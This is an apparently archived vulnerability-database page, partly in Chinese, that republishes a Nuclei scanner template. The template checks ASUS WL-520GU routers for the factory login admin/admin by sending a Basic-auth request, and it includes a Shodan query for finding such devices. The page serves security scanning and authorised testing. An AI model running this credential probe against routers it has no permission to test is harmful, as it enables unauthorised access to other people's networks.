---
title: 'asus-wl520GU-default-login: ASUS WL-520GU - Default Login'
cve: ''
severity: 高危
type: ''
vendor: ''
product: asus-wl520gu
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/asus/asus-wl520GU-default-login.yaml
biupoc_url: https://poc.biu.life/ti/7_xJn00b4BuoKjDtqZRocVfR9n6YJqDEatq9fsjdqqIJXTXXdUUzFHDoLUEyXUb6PDEq2fIK6kZCYaKkzOlLhtUmm161fxM
references:
- https://router-network.com/asus/wl-520gu
- https://www.cleancss.com/router-default/Asus/WL-520GU
- https://www.routerdefaults.org/asus/wl-520gu
- https://modemly.com/Asus-WL520GU-router-setup
- https://deconf.com/default-username-and-password-for-asus-router/
- https://www.asus.com/us/support/faq/1005263/
- https://www.asus.com/us/support/faq/109928/
- https://portforward.com/asus/passwords/
- https://www.hardreset.info/devices/asus/asus-wl-520gu/faq/factory-password/router-factory-password/
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/default-logins/asus/asus-wl520GU-default-login.yaml
---

# asus-wl520GU-default-login: ASUS WL-520GU - Default Login

> 数据来源：[BiuPoC](https://poc.biu.life/ti/7_xJn00b4BuoKjDtqZRocVfR9n6YJqDEatq9fsjdqqIJXTXXdUUzFHDoLUEyXUb6PDEq2fIK6kZCYaKkzOlLhtUmm161fxM) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：asus-wl520gu
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

ASUS WL-520GU contains a default login vulnerability. The default admin login password 'admin' was found.

## PoC

```yaml
id: asus-wl520GU-default-login

info:
  name: ASUS WL-520GU - Default Login
  author: ritikchaddha
  severity: high
  description: |
    ASUS WL-520GU contains a default login vulnerability. The default admin login password 'admin' was found.
  metadata:
    verified: true
    max-request: 1
    shodan-query: "WL-520GU"
  tags: default-login,asus,wl-520gu,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/"
    headers:
      Authorization: "Basic {{base64(username + ':' + password)}}"

    attack: pitchfork
    payloads:
      username:
        - admin
      password:
        - admin

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - 'ASUS'
          - 'WL-520GU'
          - "return 'Connected"
        condition: and

      - type: status
        status:
          - 200
# digest: 4b0a00483046022100f40f054f19bc19fa980291af156d175dcc6958f8ab230d6965d35ab3d45ec73b0221009ef158320c7626920bb003778361892be5729a7e04c345780d14e67928641d72:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_asus-wl520gu-default-login-asus-wl-520gu-default-login.yaml`](../../pocs/2025/2025_asus-wl520gu-default-login-asus-wl-520gu-default-login.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/asus/asus-wl520GU-default-login.yaml
- https://router-network.com/asus/wl-520gu
- https://www.cleancss.com/router-default/Asus/WL-520GU
- https://www.routerdefaults.org/asus/wl-520gu
- https://modemly.com/Asus-WL520GU-router-setup
- https://deconf.com/default-username-and-password-for-asus-router/
- https://www.asus.com/us/support/faq/1005263/
- https://www.asus.com/us/support/faq/109928/
- https://portforward.com/asus/passwords/
- https://www.hardreset.info/devices/asus/asus-wl-520gu/faq/factory-password/router-factory-password/
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/default-logins/asus/asus-wl520GU-default-login.yaml
